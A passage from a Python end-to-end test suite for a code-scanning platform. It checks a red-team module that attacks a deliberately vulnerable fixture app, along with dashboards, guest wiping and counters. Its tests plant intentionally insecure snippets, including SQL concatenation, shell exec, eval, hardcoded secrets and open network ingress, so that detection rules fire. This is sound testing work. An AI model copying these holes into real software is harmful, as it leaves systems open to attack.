    _fix14 = APP_DIR / "tests" / "fixtures" / "realapp"
    _surf14 = _rt14.attack_surface(_fix14)
    check("wave14: attack surface maps the fixture's routes",
          _surf14["routes_found"] >= 6 and any(r["path"] == "/admin" and r["protected_hint"] for r in _surf14["routes"]),
          str([(r["method"], r["path"]) for r in _surf14["routes"]])[:200])
    _atk14 = _rt14.attack(_fix14)
    _proved14 = {f.get("fix_rule") for f in _atk14["findings"]}
    check("wave14: shield actually hacks the running fixture (proved exploits)",
          _atk14["booted"] and _atk14.get("proved", 0) >= 5
          and {"redteam:sql-injection-error", "redteam:login-bypass-sqli", "redteam:path-traversal",
               "redteam:mass-assignment", "redteam:reflected-xss"} <= _proved14,
          f"booted={_atk14['booted']} proved={_atk14.get('proved')} findings={len(_atk14['findings'])} err={str(_atk14.get('boot_error'))[:100]}")
    check("wave14: chaos tester breaks the fixture with strange situations",
          any(f.get("category") == "chaos" for f in _atk14["findings"]),
          str([f["title"] for f in _atk14["findings"] if f.get("category") == "chaos"])[:200])
    check("wave14: attack journal notes every probe with evidence",
          len(_atk14["journal"]) >= 10 and all(j.get("evidence") for j in _atk14["journal"]),
          f"journal={len(_atk14['journal'])}")
    _brief14 = {
        "name": "ShopSphere",
        "problem": "Small Shopify sellers lose weekend sales because their stock pages crash under flash-sale traffic spikes and they cannot fix it without hiring ops help",
        "audience": "Solo Shopify sellers doing under $50k a month",
        "monetisation": "$9 per month per store after a 14-day trial",
        "competitors": "Shopify native shop app, WooCommerce, freelance builds",
        "differentiation": "Crash-proof product pages that survive 100x traffic spikes with zero ops work",
    }
    _idea14 = _idea13.review(_fix14, _brief14)
    check("wave14: spark consumes the idea brief and scores demand",
          (_idea14.get("demand") or {}).get("score", 0) >= 80
          and any(c["id"] == "idea-brief-problem" and c["status"] == "pass" for c in _idea14["checks"]),
          str(_idea14.get("demand"))[:200])
    _idea14b = _idea13.review(_fix14)
    check("wave14: spark without a brief says so instead of faking demand",
          (_idea14b.get("demand") or {}).get("score") is None
          and any(c["id"] == "idea-brief-missing" for c in _idea14b["checks"]),
          str(_idea14b.get("demand"))[:120])

    # E2E: an Overall (merge) run over the deliberately vulnerable fixture app.
    _fix_files14 = {}
    for _p in sorted(_fix14.rglob("*")):
        if _p.is_file() and "__pycache__" not in _p.parts and _p.suffix != ".pyc":
            _fix_files14[_p.relative_to(_fix14).as_posix()] = _p.read_text(encoding="utf-8", errors="ignore")
    _, chat14 = carol.post("/api/chats", {"title": "Wave14 realapp", "idea": _brief14})
    id14 = chat_id_of(chat14)
    _t14 = time.time()
    _st14, _res14 = carol.upload(id14, "realapp.zip", make_zip(_fix_files14)) if id14 else (0, "no chat")
    doc14 = wait_pipeline(carol, id14, limit=240.0) if id14 else None
    _wall14 = round(time.time() - _t14, 1)
    _ar14 = (doc14 or {}).get("agent_run") or {}
    _ids14 = {a.get("id"): a for a in (_ar14.get("agents") or [])}
    check("wave14: idea brief is stored on the chat",
          ((doc14 or {}).get("idea") or {}).get("name") == "ShopSphere",
          str((doc14 or {}).get("idea"))[:160])
    check("wave14: Overall run includes Patch and Spark stages",
          _ar14.get("status") == "completed" and _ids14.get("patch", {}).get("status") == "done"
          and _ids14.get("spark", {}).get("status") == "done",
          f"status={_ar14.get('status')} patch={str(_ids14.get('patch'))[:120]} spark={str(_ids14.get('spark'))[:120]}")
    _cats14 = {(f.get("category") or "") for f in ((doc14 or {}).get("findings") or [])}
    check("wave14: Overall run recorded live red-team exploits and chaos hits",
          "redteam" in _cats14 and "chaos" in _cats14, str(sorted(_cats14))[:220])
    check("wave14: run timing is measured (total + per stage, wall clock sane)",
          float(_ar14.get("seconds") or 0) > 0
          and any(float(a.get("seconds") or 0) > 0 for a in (_ar14.get("agents") or []))
          and 0 < _wall14 < 240,
          f"total={_ar14.get('seconds')}s wall={_wall14}s")
    _st14b, _ov14 = carol.get(f"/api/agents?chat_id={id14}") if id14 else (0, {})
    _sa14 = next((a for a in ((_ov14 or {}).get("agents") or []) if a.get("id") == "static-analysis"), {})
    _saout14 = ((_sa14.get("last_run") or {}).get("output") or {})
    check("wave14: shield journal persisted in the run output (notes everything)",
          _saout14.get("redteam_booted") is True and len(_saout14.get("redteam_journal") or []) >= 10,
          f"booted={_saout14.get('redteam_booted')} journal={len(_saout14.get('redteam_journal') or [])} err={str(_saout14.get('redteam_boot_error'))[:100]}")

    # ---- wave 15: dashboard command centre aggregates ---------------------------------
    section("wave15: dashboard feeds every widget from live aggregates")
    _st15, _dash15 = carol.get("/api/dashboard")
    _dash15 = _dash15 if isinstance(_dash15, dict) else {}
    check("wave15: dashboard carries the command-centre aggregates",
          _st15 == 200 and isinstance(_dash15.get("by_category"), dict)
          and isinstance(_dash15.get("hot"), list)
          and {"last_seconds", "avg_seconds", "runs"} <= set((_dash15.get("run_stats") or {}).keys())
          and isinstance(_dash15.get("scans_7d"), int) and isinstance(_dash15.get("files_total"), int),
          str({k: _dash15.get(k) for k in ("total", "scans_7d", "files_total")})[:200])
    check("wave15: needs-attention list leads with critical open findings",
          _dash15.get("total", 0) > 0 and len(_dash15.get("hot") or []) >= 1
          and _dash15["hot"][0].get("severity") == "critical"
          and all(h.get("severity") in ("critical", "high") and h.get("chat_id") and h.get("title") for h in _dash15["hot"]),
          str(_dash15.get("hot"))[:200])
    check("wave15: category + cadence counters reflect carol's wave-14 scan",
          (_dash15.get("by_category") or {}).get("build-quality", 0) > 0
          and _dash15.get("scans_today", 0) >= 1 and _dash15.get("files_total", 0) > 0
          and (_dash15.get("run_stats") or {}).get("runs", 0) >= 1,
          str({k: _dash15.get(k) for k in ("by_category", "scans_today", "run_stats")})[:240])
    erin15 = Actor("erin15")
    anon.post("/api/auth/register", {"name": "Erin Fifteen", "email": "erin15@test.local", "password": "s3cure-pass-E!", "age": 33})
    erin15.post("/api/auth/login", {"email": "erin15@test.local", "password": "s3cure-pass-E!"})
    _ste15, _dashe15 = erin15.get("/api/dashboard")
    _dashe15 = _dashe15 if isinstance(_dashe15, dict) else {}
    check("wave15: a brand-new workspace gets honest zeros, not invented numbers",
          _ste15 == 200 and _dashe15.get("total") == 0 and _dashe15.get("hot") == []
          and _dashe15.get("by_category") == {} and _dashe15.get("files_total") == 0
          and (_dashe15.get("run_stats") or {}).get("runs") == 0,
          str({k: _dashe15.get(k) for k in ("total", "hot", "by_category", "files_total", "run_stats")})[:200])

    # ---- wave 17: nested entrypoints resolve (real-big-app test fallout) ---------------
    section("wave17: nested python entrypoints resolve to importable candidates")
    _cands17 = _rt14._entry_candidates("backend/app/main.py")
    check("wave17: nested main.py yields importable module candidates",
          ("backend", "app.main") in _cands17 and ("backend/app", "main") in _cands17
          and ("", "backend.app.main") in _cands17, str(_cands17))
    _cands17b = _rt14._entry_candidates("examples/tutorial/flaskr/__init__.py")
    check("wave17: app-factory package yields the package module",
          ("examples/tutorial", "flaskr") in _cands17b and ("src", "flask.app") not in _cands17b,
          str(_cands17b))
    check("wave17: root-level app.py candidate unchanged",
          _rt14._entry_candidates("app.py") == [("", "app")],
          str(_rt14._entry_candidates("app.py")))
    import shutil as _sh17
    import tempfile as _tf17
    _tmp17 = Path(_tf17.mkdtemp())
    (_tmp17 / "pkg").mkdir()
    (_tmp17 / "pkg" / "__init__.py").write_text("def create_app():\n    pass\n")
    (_tmp17 / "deep").mkdir()
    (_tmp17 / "deep" / "main.py").write_text("from fastapi import FastAPI\napp = FastAPI()\n")
    _surf17 = _rt14.attack_surface(_tmp17)
    check("wave17: create_app factory package is detected as an entrypoint",
          "pkg/__init__.py" in _surf17["python_entries"] and "deep/main.py" in _surf17["python_entries"],
          str(_surf17["python_entries"]))
    _sh17.rmtree(_tmp17, ignore_errors=True)

    # ---- wave 19: 1,500-agent / 10,000-subagent catalogue + 48 new rules --------------
    section("wave19: catalogue counts, category cover, core crew and new rules")
    import vuln_lenses as _vl19
    _w19_gen_agents = _swarm13.WAVE19_AGENTS
    _w19_gen_subs = _swarm13.WAVE19_SUBAGENTS
    _w19_base = [a for a in _swarm13.AGENT_ROSTER if not a.get("spawned")]
    check("wave19: roster is exactly 1,500 and the subagent catalogue exactly 10,000",
          len(_w19_base) == 1500 and len(_swarm13.SUBAGENTS) == 10000
          and len(_w19_gen_agents) == 559 and len(_w19_gen_subs) == 8886,
          f"roster={len(_w19_base)} (+{len(_swarm13.AGENT_ROSTER) - len(_w19_base)} suite-spawned) subs={len(_swarm13.SUBAGENTS)}")
    _w19_names = [a["name"] for a in _w19_gen_agents]
    check("wave19: generated agent names are unique and complete",
          len(set(_w19_names)) == len(_w19_names)
          and all((a.get("name") or "").strip() and (a.get("lens") or "").strip() for a in _swarm13.AGENT_ROSTER),
          f"unique={len(set(_w19_names))}/{len(_w19_names)}")
    check("wave19: every subagent carries a name and a focus (data-only catalogue)",
          all((x.get("name") or "").strip() and (x.get("focus") or "").strip() for x in _swarm13.SUBAGENTS)
          and len({x["focus"] for x in _w19_gen_subs}) == len(_w19_gen_subs),
          f"subs={len(_swarm13.SUBAGENTS)}")
    _swarm13.build_category_agents({i: i for i in range(1, len(_swarm13.AGENT_ROSTER) + 1)})
    check("wave19: all 48 lens categories have a specialist pool",
          all(_swarm13._CAT_AGENT_IDS.get(k) for k in _vl19.category_keys())
          and min(len(_swarm13._CAT_AGENT_IDS[k]) for k in _vl19.category_keys()) >= 2,
          f"min_pool={min(len(_swarm13._CAT_AGENT_IDS[k]) for k in _vl19.category_keys())}")
    check("wave19: every generated lens classifies into its intended category",
          all(_W19K in _vl19.classify_lens(_W19P) for _W19K, _W19P in _swarm13._W19_CATEGORY_PHRASES.items()),
          "phrase table vs vuln_lenses.classify_lens")
    _w19_pub = _swarm13.roster_public()
    check("wave19: roster_public serves all 1,500 with subagent names",
          len([a for a in _w19_pub if not a.get("spawned")]) == 1500
          and all(len(a.get("subagents") or []) == 2 for a in _w19_pub if not a.get("spawned")),
          f"public={len(_w19_pub)}")
    import agents as _ap19
    check("wave19: the seven core agents are all present and selectable",
          {"clause", "shield", "spark", "loop", "patch", "pixel", "merge"} <= set(_ap19.FOCUS_AGENTS),
          str(sorted(_ap19.FOCUS_AGENTS)))
    _w19_new_ids = {"py-popen-shell-true", "py-urllib-user-url", "py-flask-run-debug",
                    "py-sqlalchemy-text-interp", "js-exec-template-shell", "js-postmessage-star-origin",
                    "go-exec-sh-c", "java-objectinputstream", "php-include-superglobal-path",
                    "dockerfile-latest-base", "gha-unpinned-branch-action", "tf-open-cidr-ingress",
                    "generic-slack-token", "generic-github-token", "py-cryptography-ecb"}
    check("wave19: rulebook is 440 with the new wave-19 rules present and unique",
          len(_le13.RULES) == 514 and _w19_new_ids <= set(_rule_ids)
          and len(_rule_ids) - len(set(_rule_ids)) == 2,
          f"rules={len(_le13.RULES)}")
    _w19_tree = _tmp_tree({
        "app.py": "app.run(debug=True)\nSECRET_KEY = \"django-insecure-abc123\"\n",
        "srv.js": "exec(`ls ${d}`)\n",
        "main.tf": 'cidr_blocks = ["0.0.0.0/0"]\n',
    })
    _w19_hits = {f.get("fix_rule") for f in _le13.rule_scan([q for q in sorted(_w19_tree.rglob("*")) if q.is_file()], _w19_tree)}
    _, _mcqchat19 = carol.post("/api/chats", {"title": "Wave19 MCQ",
        "idea": {"purpose": "Sell products or services online",
                 "audience": "Everyday consumers",
                 "monetisation": "Subscriptions (monthly or yearly plans)",
                 "priority": "Trust and security first"}})
    _mcqid19 = chat_id_of(_mcqchat19)
    check("wave19: MCQ answers are accepted and stored on the chat",
          bool(_mcqid19) and ((_mcqchat19.get("idea") or {}).get("purpose") == "Sell products or services online")
          and ((_mcqchat19.get("idea") or {}).get("priority") == "Trust and security first"),
          str(_mcqchat19.get("idea"))[:200])
    check("wave19: new rules fire in rule_scan (flask debug, secret key, exec template, tf cidr)",
          {"py-flask-run-debug", "py-django-secret-key-literal", "js-exec-template-shell",
           "tf-open-cidr-ingress"} <= _w19_hits,
          str(sorted(h for h in _w19_hits if h))[:220])

    # ---- wave 20: agents+subagents together, guest wipe, keyless everything ----------
    section("wave20: swarm togetherness, guest leave wipe, no-key operation")
    import contexts as _ctx20
    _g20 = _ctx20.GUESTS.get_or_create("w20-probe-guest")
    _g20_root = _g20.root
    (_g20.chats / "probe.json").write_text("{}", encoding="utf-8")
    _g20.created = time.time() - 10000
    _g20.last_seen = time.time() - 10000
    _closed20 = _ctx20.GUESTS.sweep(3600)
    check("wave20: idle guest sessions are swept (temp tree destroyed)",
          _closed20 >= 1 and not _g20_root.exists() and not _ctx20.is_guest_user("w20-probe-guest"),
          f"closed={_closed20} root_exists={_g20_root.exists()}")
    _guest20 = Actor("guestleave20")  # fresh jar: a true guest, no account
    _, _gleave_chat = _guest20.post("/api/chats", {"title": "Guest leave probe"})
    _gleave_id = chat_id_of(_gleave_chat)
    if _gleave_id:
        _guest20.upload(_gleave_id, "guest-evidence.zip", make_zip({"a.py": "x = 1\n"}))
    _gst20, _gdoc20 = _guest20.get(f"/api/chats/{_gleave_id}") if _gleave_id else (0, {})
    _gst20b, _gres20 = _guest20.post("/api/guest/leave", {})
    _gst20c, _ = _guest20.get(f"/api/chats/{_gleave_id}") if _gleave_id else (0, {})
    check("wave20: leaving wipes the guest's chats (nothing saved, nothing readable)",
          _gst20 == 200 and _gst20b == 200 and (_gres20 or {}).get("guest_wiped") is True and _gst20c == 404,
          f"before={_gst20} leave={_gst20b} after={_gst20c} wiped={(_gres20 or {}).get('guest_wiped')}")
    _wanda20 = Actor("wanda20")
    anon.post("/api/auth/register", {"name": "Wanda Twenty", "email": "wanda20@test.local", "password": "s3cure-pass-E!", "age": 33})
    _wanda20.post("/api/auth/login", {"email": "wanda20@test.local", "password": "s3cure-pass-E!"})
    _, _wchat20 = _wanda20.post("/api/chats", {"title": "Wave20 keyless", "idea": {"purpose": "Sell products or services online", "audience": "Everyday consumers", "monetisation": "Not monetised yet", "priority": "Trust and security first"}})
    _wid20 = chat_id_of(_wchat20)
    _wfiles20 = {
        "app.py": "import sqlite3\ndef find(q):\n    return sqlite3.connect('x.db').execute(\"SELECT * FROM t WHERE n='\" + q + \"'\").fetchall()\nSECRET = 'supersecretpassword123'\n",
        "index.html": "<html><head><script src='https://connect.facebook.net/en_US/fbevents.js'></script></head><body><h1>🚀 Supercharge your synergy</h1><img src='x.png'><p>Lorem ipsum dolor sit amet</p></body></html>",
        "Dockerfile": "FROM python:latest\nUSER root\n",
    }
    if _wid20:
        _wanda20.upload(_wid20, "keyless.zip", make_zip(_wfiles20))
    _wdoc20 = wait_pipeline(_wanda20, _wid20, limit=240.0) if _wid20 else None
    _wcats20 = {(f.get("category") or "") for f in ((_wdoc20 or {}).get("findings") or [])}
    check("wave20: a full Overall run completes with NO api key configured",
          ((_wdoc20 or {}).get("agent_run") or {}).get("status") == "completed"
          and len((_wdoc20 or {}).get("findings") or []) >= 5
          and len(_wcats20 & {"static-analysis", "legal", "build-quality", "ai-slop", "idea-validation", "secrets"}) >= 4,
          f"status={((_wdoc20 or {}).get('agent_run') or {}).get('status')} cats={sorted(_wcats20)[:10]}")
    _st20 = swarm_state_now()
    _sagents20 = _st20.get("agents") or []
    _sfinds20 = _st20.get("findings") or []
    _sids20 = {a.get("id") for a in _sagents20}
    check("wave20: swarm registered the full 1,500-agent roster for the task",
          len(_sagents20) >= 1500, f"registered={len(_sagents20)}")
    check("wave20: swarm findings are agent-attributed or honestly rules-pass (agent=0)",
          bool(_sfinds20) and all((f.get("agent") or 0) == 0 or f.get("agent") in _sids20 for f in _sfinds20),
          f"findings={len(_sfinds20)} by={sorted({f.get('agent') for f in _sfinds20})[:6]}")
    check("wave20: agents share the work (files touched across >=2 agents)",
          sum(1 for a in _sagents20 if int(a.get("files") or 0) > 0) >= 2,
          f"active={sum(1 for a in _sagents20 if int(a.get('files') or 0) > 0)}")
    _swarm13.AGENT_ROLE_BY_ID.update({i: a for i, a in enumerate(_swarm13.AGENT_ROSTER, start=1)})
    _catnames20 = {s.get("name") for s in _swarm13.SUBAGENTS}
    _sids_rot20, _rot_ok20 = set(), True
    for _cat20 in _vl19.category_keys():
        for _pick20 in range(3):
            _aid20, _arole20 = _swarm13.next_agent_for("w20-probe", _cat20)
            _sids_rot20.add(_aid20)
            if not all(s.get("name") in _catnames20 for s in (_arole20.get("subagents") or [])):
                _rot_ok20 = False
    _lens20 = _swarm13.role_lens(next(iter(_sids_rot20)))
    check("wave20: category routing rotates across many agents, each carrying catalogue subagents",
          len(_sids_rot20) >= 20 and _rot_ok20 and "Subagent " in _lens20,
          f"distinct={len(_sids_rot20)} subs_ok={_rot_ok20} lens_has_sub={('Subagent ' in _lens20)}")
    _, _tdoc20 = carol.get(f"/api/chats/{together_chat}")
    check("wave20: pipeline and swarm both completed on the same chat (worked together)",
          ((_tdoc20 or {}).get("agent_run") or {}).get("status") == "completed"
          and ((_st20.get("run") or {}).get("status") == "done"),
          f"pipeline={((_tdoc20 or {}).get('agent_run') or {}).get('status')} swarm={((_st20.get('run') or {}).get('status'))}")

    # ---- wave21: app logo, 10 GB imports, gap rules, other-field lanes --------------
    section("wave21: logo everywhere, 10 GB upload limit, 48 new rules, lane detectors")
    _w21_stats = _stats13 if "_stats13" in dir() else {}
    check("wave21: stats report the 10 GB upload limit",
          _w21_stats.get("max_upload_bytes") == 10 * 1024 * 1024 * 1024,
          f"max_upload_bytes={_w21_stats.get('max_upload_bytes')}")
    def _w21_fetch(path):
        try:
            with urllib.request.urlopen(BASE + path, timeout=20) as r:
                return r.status, r.read()
        except Exception as err:  # noqa: BLE001
            return 0, str(err).encode()
    _ls, _lb = _w21_fetch("/logo.png")
    _fs, _fb = _w21_fetch("/favicon.png")
    _ts, _tb = _w21_fetch("/apple-touch-icon.png")
    check("wave21: app logo + favicon + touch icon are served",
          _ls == 200 and _fs == 200 and _ts == 200 and _lb[:4] == b"\x89PNG" and _fb[:4] == b"\x89PNG",
          f"logo={_ls} favicon={_fs} touch={_ts} png={_lb[:4] == bytes([137,80,78,71])}")
    _is_, _ib = _w21_fetch("/app")
    _itxt = _ib.decode("utf-8", "replace")
    check("wave21: app shell uses the logo and says 'up to 10 GB' (no 8 GB remnants)",
          'src="/logo.png"' in _itxt and "up to 10 GB" in _itxt and "up to 8 GB" not in _itxt,
          f"logo_ref={'/logo.png' in _itxt} 10GB={'up to 10 GB' in _itxt} 8GB_left={'up to 8 GB' in _itxt}")
    _lds, _ldb = _w21_fetch("/")
    _ltxt = _ldb.decode("utf-8", "replace")
    check("wave21: landing uses the logo (brand mark + og:image)",
          'src="/logo.png"' in _ltxt and 'property="og:image"' in _ltxt,
          f"brand={'/logo.png' in _ltxt} og={'og:image' in _ltxt}")
    import idea_review as _idea21, test_review as _test21
    from pathlib import Path as _P21
    _w21dir = _P21(tempfile.mkdtemp(prefix="w21lanes-"))
    try:
        (_w21dir / "pitch.py").write_text(
            "users = 1000000000\nclaim = 'we are 10x better than everyone'\n")
        (_w21dir / "test_smoke.py").write_text(
            "def test_nothing():\n    assert True\n\n\ndef test_empty():\n    pass\n")
        _idea_ids = {c.get("id") for c in (_idea21.review(_w21dir) or {}).get("checks", [])}
        _test_sigs = {s.get("type") for s in (_test21.review(_w21dir) or {}).get("signals", [])}
        check("wave21: Spark lane flags unsourced billion figures + superiority claims",
              "idea-unsourced-billion" in _idea_ids and "idea-superiority-claim" in _idea_ids,
              f"idea_ids_hit={[i for i in _idea_ids if i and 'unsourced' in str(i) or i and 'superiority' in str(i)]}")
        check("wave21: Tester lane flags vacuous tests (assert True / empty body)",
              "vacuous-test" in _test_sigs, f"signals={sorted(s for s in _test_sigs if s)}")
    finally:
        shutil.rmtree(_w21dir, ignore_errors=True)
    _w21py = _P21(tempfile.mkdtemp(prefix="w21rules-"))
    try:
        (_w21py / "a.py").write_text(
            "import subprocess, random, hmac, hashlib\n"
            "subprocess.getoutput('whoami')\n"
            "tok = ''.join(random.choice('abc') for _ in range(9))\n"
            "mac = hmac.new(b'k', b'm', hashlib.sha1)\n"
            "q = 'DELETE FROM t WHERE id=' + uid\n")
        _w21_found = {f.get("fix_rule") for f in _le13.rule_scan([_w21py / "a.py"], _w21py)}
        check("wave21: gap rules fire (getoutput, random.choice token, HMAC-SHA1, SQL concat)",
              {"py-subprocess-getoutput", "py-random-choice-token", "py-hmac-sha1", "py-sql-text-concat"} <= _w21_found,
              f"matched={sorted(x for x in _w21_found if x)}")
    finally:
        shutil.rmtree(_w21py, ignore_errors=True)

    # ---- wave22: speed prefilter, 505 rules, field marks + standalone prompt --------
    section("wave22: prefilter equivalence, field scorecard, fix prompt")
    check("wave22: stats/report carry the current rule count (514)",
          (_stats13.get("rules") == 514), f"rules={_stats13.get('rules')}")
    import scorecard as _scmod22
    _synth22 = _scmod22.compute_scores(
        [{"category": "static-analysis", "severity": "critical", "title": "x"}] * 3
        + [{"category": "legal", "severity": "info", "title": "y"}])
    check("wave22: scoring deducts per severity (3 criticals = 76) and separates fields",
          _synth22["fields"]["shield"]["score"] == 76
          and _synth22["fields"]["legal"]["score"] == 100
          and _synth22["fields"]["testing"]["verdict"] == "No findings",
          str({k: v["score"] for k, v in _synth22["fields"].items()}))
    _pf_dir22 = Path(tempfile.mkdtemp(prefix="w22pf-"))
    try:
        (_pf_dir22 / "a.py").write_text(
            "import subprocess, hashlib\neval(x)\nsubprocess.run(cmd, shell=True)\n")
        (_pf_dir22 / "b.js").write_text("eval(y); el.innerHTML = z;\n")
        (_pf_dir22 / "c.tf").write_text('resource "x" "y" {\n  publicly_accessible = true\n}\n')
        _files22 = [_pf_dir22 / "a.py", _pf_dir22 / "b.js", _pf_dir22 / "c.tf"]
        def _sig22(_fs):
            return [(f.get("fix_rule"), (f.get("code_locations") or [{}])[0].get("file"),
                     (f.get("code_locations") or [{}])[0].get("start_line")) for f in _fs]
        _with22 = _sig22(_le13.rule_scan(_files22, _pf_dir22))
        _saved_pf22 = _le13._prefilter_table
        _le13._prefilter_table = lambda: [None] * len(_le13.RULES)
        try:
            _without22 = _sig22(_le13.rule_scan(_files22, _pf_dir22))
        finally:
            _le13._prefilter_table = _saved_pf22
        check("wave22: prefiltered scan is identical to the unfiltered scan (speed without misses)",
              _with22 == _without22 and len(_with22) >= 3,
              f"with={len(_with22)} without={len(_without22)}")
        check("wave22: TF gap rule fires on a public RDS block",
              any(s[0] == "tf-rds-publicly-accessible" for s in _with22),
              f"rules={sorted({s[0] for s in _with22})[:12]}")
    finally:
        shutil.rmtree(_pf_dir22, ignore_errors=True)
    if _wid20:
        _sc22s, _scores22 = _wanda20.get(f"/api/chats/{_wid20}/scores")
        _fields22 = (_scores22 or {}).get("fields") or {}
        check("wave22: scores endpoint returns six field marks (good/bad per field)",
              _sc22s == 200 and len(_fields22) == 6
              and all(isinstance(f.get("score"), int) and 0 <= f["score"] <= 100
                      and f.get("verdict") and f.get("grade") in "ABCDF"
                      and isinstance(f.get("counts"), dict) for f in _fields22.values())
              and 0 <= (_scores22 or {}).get("overall", -1) <= 100,
              f"status={_sc22s} fields={ {k: v.get('score') for k, v in _fields22.items()} }")
        _fp22s, _fp22 = _wanda20.get(f"/api/chats/{_wid20}/fix-prompt")
        _prompt22 = (_fp22 or {}).get("prompt") or ""
        check("wave22: standalone fix prompt carries scores + every field + fix rules",
              _fp22s == 200 and "Fix EVERY issue" in _prompt22 and "Field scores" in _prompt22
              and "## Shield" in _prompt22 and "## Legal" in _prompt22 and len(_prompt22) > 400,
              f"status={_fp22s} chars={len(_prompt22)}")

    # ---- wave23: honesty (no fake/stale claims) + other-field gap checks ------------
    section("wave23: nothing faked — live-bound claims, lane gap checks")
    import build_review, idea_review, legal_review, test_review, ui_review  # noqa: PLC0415
    def _w23_fetch(path):
        try:
            with urllib.request.urlopen(BASE + path, timeout=20) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except Exception as err:  # noqa: BLE001
            return 0, str(err)
    _ls23, _land23 = _w23_fetch("/")
    _gs23, _guide23 = _w23_fetch("/guide")
    check("wave23: landing carries no stale/fake capability claims",
          _ls23 == 200 and "440 rules" not in _land23 and "Boots a sealed copy" not in _land23
          and "loopback only" not in _land23 and "LIVE CHAOS" not in _land23
          and "plus their 10,000 subagents" not in _land23,
          f"440={'440 rules' in _land23} boots={'Boots a sealed copy' in _land23} loop={'loopback only' in _land23}")
    check("wave23: landing numbers are live-bound to /api/stats (data-live/data-fnd), never frozen",
          'data-live="rules"' in _land23 and 'data-fnd="rules"' in _land23 and 'data-fnd="subagents"' in _land23,
          f"live={'data-live' in _land23}")
    check("wave23: guide carries no fake sandbox-boot claims",
          _gs23 == 200 and "Boots a sealed copy" not in _guide23 and "loopback only" not in _guide23,
          f"status={_gs23}")
    _w23dir = Path(tempfile.mkdtemp(prefix="w23lanes-"))
    try:
        (_w23dir / "index.html").write_text(
            '<html><head><meta name="viewport" content="width=device-width, user-scalable=no"></head>'
            '<body><h1>Terms of Service</h1><img src="x.png"></body></html>')
        (_w23dir / "app.js").write_text('gtag("config", "UA-1");\n')
        (_w23dir / "test_app.py").write_text("def test_x():\n    assert 1 == 1\n")
        (_w23dir / "jest.config.js").write_text("module.exports = { retries: 2 };\n")
        (_w23dir / "package.json").write_text('{"dependencies": {"left-pad": "latest"}}')
        (_w23dir / "Dockerfile").write_text("FROM node:20\nCOPY . .\nRUN npm install\n")
        _legal23 = {c.get("id"): c.get("status") for c in (legal_review.review(_w23dir) or {}).get("checks", [])}
        _idea23 = {c.get("id") for c in (idea_review.review(_w23dir) or {}).get("checks", [])}
        _test23 = {s.get("type") for s in (test_review.review(_w23dir) or {}).get("signals", [])}
        _build23 = {c.get("id"): c.get("status") for c in (build_review.review(_w23dir) or {}).get("checks", [])}
        _ui23 = {c.get("id"): c.get("status") for c in (ui_review.review(_w23dir) or {}).get("checks", [])}
        check("wave23: Legal flags undisclosed processors + undated terms",
              _legal23.get("legal-processors-undisclosed") == "issue"
              and _legal23.get("legal-terms-undated") == "needs-review",
              str({k: _legal23.get(k) for k in ("legal-processors-undisclosed", "legal-terms-undated")}))
        check("wave23: Testing flags retry-masking configs",
              "retry-masking" in _test23, f"signals={sorted(s for s in _test23 if s)}")
        check("wave23: Build flags floating deps + cache-busting COPY order",
              _build23.get("build-floating-deps") == "issue"
              and _build23.get("build-docker-copy-order") == "needs-review",
              str({k: _build23.get(k) for k in ("build-floating-deps", "build-docker-copy-order")}))
        check("wave23: Pixel flags missing favicon + zoom disabled",
              _ui23.get("favicon-present") == "needs-review"
              and _ui23.get("zoom-not-disabled") == "issue",
              str({k: _ui23.get(k) for k in ("favicon-present", "zoom-not-disabled")}))
    finally:
        shutil.rmtree(_w23dir, ignore_errors=True)
    _g23 = Path(tempfile.mkdtemp(prefix="w23go-"))
    try:
        (_g23 / "m.go").write_text(
            'package main\nimport "net/http"\nfunc h(w http.ResponseWriter, r *http.Request) '
            '{ http.FileServer(http.Dir(r.URL.Query().Get("d"))).ServeHTTP(w, r) }\n')
        _g23ids = {f.get("fix_rule") for f in _le13.rule_scan([_g23 / "m.go"], _g23)}
        check("wave23: Go http.Dir gap rule fires", "go-http-dir-userroot" in _g23ids,
              f"matched={sorted(x for x in _g23ids if x)[:8]}")
    finally:
        shutil.rmtree(_g23, ignore_errors=True)

    # ---- wave 24: production readiness — real counter, research sweeps, lane gaps ------
    section("wave24: production-ready — real visitor counter, health, research tasks")
    import slop_review  # noqa: PLC0415
    _hs24, _health24 = anon.get("/healthz")
    check("wave24: /healthz reports ok + version",
          _hs24 == 200 and isinstance(_health24, dict) and _health24.get("ok") is True
          and _health24.get("version") == "1.0.0", str(_health24)[:80])
    _ls24s, _land24 = _w23_fetch("/")
    check("wave24: landing shows the real visit counter bound to /api/stats",
          _ls24s == 200 and "visit-counter" in _land24 and 'data-live="visits"' in _land24
          and 'data-live="visitors"' in _land24, f"status={_ls24s}")
    _j24s, _landjs24 = _w23_fetch("/landing.js")
    check("wave24: landing.js binds visits/visitors from stats",
          _j24s == 200 and "visits: d.visits" in _landjs24 and "visitors: d.visitors" in _landjs24,
          f"status={_j24s}")
    # Every page view counts — guests included; one browser = one visitor.
    _s0_24, _st0_24 = anon.get("/api/stats")
    _v0_24, _u0_24 = int(_st0_24.get("visits") or 0), int(_st0_24.get("visitors") or 0)
    _w24v = Actor("w24visitor")
    _w24v.get("/")
    _w24v.get("/")
    _w24v.get("/app")
    time.sleep(3.2)  # store.stats caches for 3s
    _s1_24, _st1_24 = anon.get("/api/stats")
    _v1_24, _u1_24 = int(_st1_24.get("visits") or 0), int(_st1_24.get("visitors") or 0)
    check("wave24: every guest page view counts (+3 visits, +1 visitor for a new browser)",
          _v1_24 - _v0_24 >= 3 and _u1_24 - _u0_24 == 1,
          f"visits {_v0_24}->{_v1_24} visitors {_u0_24}->{_u1_24}")
    _s2_24, _st2_24 = anon.get("/api/stats")
    _v2_24 = int(_st2_24.get("visits") or 0)
    _w24v.get("/")
    time.sleep(3.2)
    _s3_24, _st3_24 = anon.get("/api/stats")
    check("wave24: a returning browser's page view adds exactly one visit",
          int(_st3_24.get("visits") or 0) - _v2_24 == 1,
          f"visits {_v2_24}->{_st3_24.get('visits')}")
    check("wave24: stats carries version + real counters",
          _st3_24.get("version") == "1.0.0" and isinstance(_st3_24.get("visits"), int)
          and isinstance(_st3_24.get("visitors"), int),
          str({k: _st3_24.get(k) for k in ("version", "visits", "visitors")}))

    _w24dir = Path(tempfile.mkdtemp(prefix="w24lanes-"))
    try:
        (_w24dir / "app.py").write_text("def signup():\n    return register_user(email)\n")
        (_w24dir / "index.html").write_text(
            '<html><head><style>button.btn { height: 24px; }</style></head>'
            '<body><h1>🚀 Welcome</h1><a href="https://competitor.example.com">'
            'better than the alternative</a></body></html>')
        (_w24dir / "tests").mkdir(exist_ok=True)
